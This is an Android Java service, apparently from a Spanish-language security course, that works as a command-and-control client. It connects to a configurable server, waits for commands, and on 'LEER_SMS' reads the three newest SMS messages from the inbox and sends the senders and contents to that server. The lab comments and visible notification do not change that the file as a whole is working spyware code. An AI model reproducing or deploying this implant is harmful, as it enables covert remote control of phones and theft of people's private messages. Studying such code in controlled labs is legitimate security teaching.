package com.curso.controlapp;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.Socket;

public class ConnectionService extends Service {
    private static final String TAG = "C2_Lab_Client";
    private static final String CHANNEL_ID = "lab_control_channel";

    // CONFIGURACIÓN LOCAL: Cambia esto por tu IP local real de tu máquina
    private static final String SERVER_IP = "0.0.0.0";
    private static final int SERVER_PORT = 8080;

    private boolean isRunning = false;
    private Thread networkThread;
    private Socket socket;

    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "[*] Servicio de conexión creado.");

        // Registrar servicio en primer plano utilizando componentes 100% nativos de Android
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Canal de Laboratorio de Seguridad",
                    NotificationManager.IMPORTANCE_LOW
            );

            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }

            // Construir la notificación usando el Builder nativo del sistema
            Notification.Builder builder = new Notification.Builder(this, CHANNEL_ID)
                    .setContentTitle("Lab Control Activo")
                    .setContentText("Ejecutando monitoreo de red controlado...")
                    .setSmallIcon(android.R.drawable.ic_dialog_info);

            startForeground(1, builder.build());
            Log.d(TAG, "[+] Servicio promovido a Foreground de manera nativa.");
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (!isRunning) {
            isRunning = true;
            networkThread = new Thread(new NetworkRunnable());
            networkThread.start();
            Log.d(TAG, "[*] Hilo de red iniciado.");
        }
        return START_STICKY;
    }

    private class NetworkRunnable implements Runnable {
        @Override
        public void run() {
            try {
                Log.d(TAG, "[*] Intentando conectar a " + SERVER_IP + ":" + SERVER_PORT);
                socket = new Socket(SERVER_IP, SERVER_PORT);
                Log.d(TAG, "[+] Conexión establecida con el servidor C2.");

                BufferedReader reader = new BufferedReader(new InputStreamReader(socket.getInputStream(), "UTF-8"));
                PrintWriter writer = new PrintWriter(socket.getOutputStream(), true);

                while (isRunning) {
                    String comando = reader.readLine();
                    if (comando == null || comando.equalsIgnoreCase("SALIR")) {
                        Log.d(TAG, "[-] El servidor solicitó cerrar la conexión.");
                        break;
                    }

                    Log.d(TAG, "[Comando Recibido]: " + comando);

                    String respuesta;
                    if (comando.equalsIgnoreCase("PING")) {
                        respuesta = "PONG - Dispositivo Android activo y respondiendo.";
                    } else if (comando.equalsIgnoreCase("LEER_SMS")) {
                        respuesta = obtenerSimulacionSMS();
                    } else {
                        respuesta = "Comando desconocido por el dispositivo.";
                    }

                    writer.println(respuesta);
                }

            } catch (Exception e) {
                Log.e(TAG, "[-] Error en el canal de red: " + e.getMessage());
            } finally {
                finalizarConexion();
            }
        }
    }

    private String obtenerSimulacionSMS() {
        StringBuilder smsBuilder = new StringBuilder();
        try {
            Uri uriSms = Uri.parse("content://sms/inbox");
            Cursor cursor = getContentResolver().query(uriSms, new String[]{"_id", "address", "body"}, null, null, "date DESC");

            if (cursor != null && cursor.moveToFirst()) {
                int iteraciones = 0;
                do {
                    String numero = cursor.getString(cursor.getColumnIndexOrThrow("address"));
                    String contenido = cursor.getString(cursor.getColumnIndexOrThrow("body"));

                    smsBuilder.append("[").append(numero).append("]: ").append(contenido).append("\n");
                    iteraciones++;

                    if (iteraciones >= 3) break;
                } while (cursor.moveToNext());
                cursor.close();
            } else {
                smsBuilder.append("[!] No se encontraron SMS en la bandeja de entrada.");
            }
        } catch (SecurityException e) {
            smsBuilder.append("[❌ ERROR]: Permiso READ_SMS denegado explícitamente por el usuario.");
        } catch (Exception e) {
            smsBuilder.append("[⚠️ ERROR]: Falla al leer la base de datos de SMS local.");
        }
        return smsBuilder.toString();
    }

    private void finalizarConexion() {
        isRunning = false;
        try {
            if (socket != null && !socket.isClosed()) {
                socket.close();
            }
        } catch (Exception e) {
            Log.e(TAG, "Error al cerrar el socket: " + e.getMessage());
        }
        Log.d(TAG, "[-] Conexión de red finalizada.");
        stopSelf();
    }

    @Override
    public void onDestroy() {
        finalizarConexion();
        super.onDestroy();
        Log.d(TAG, "[*] Servicio destruido.");
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}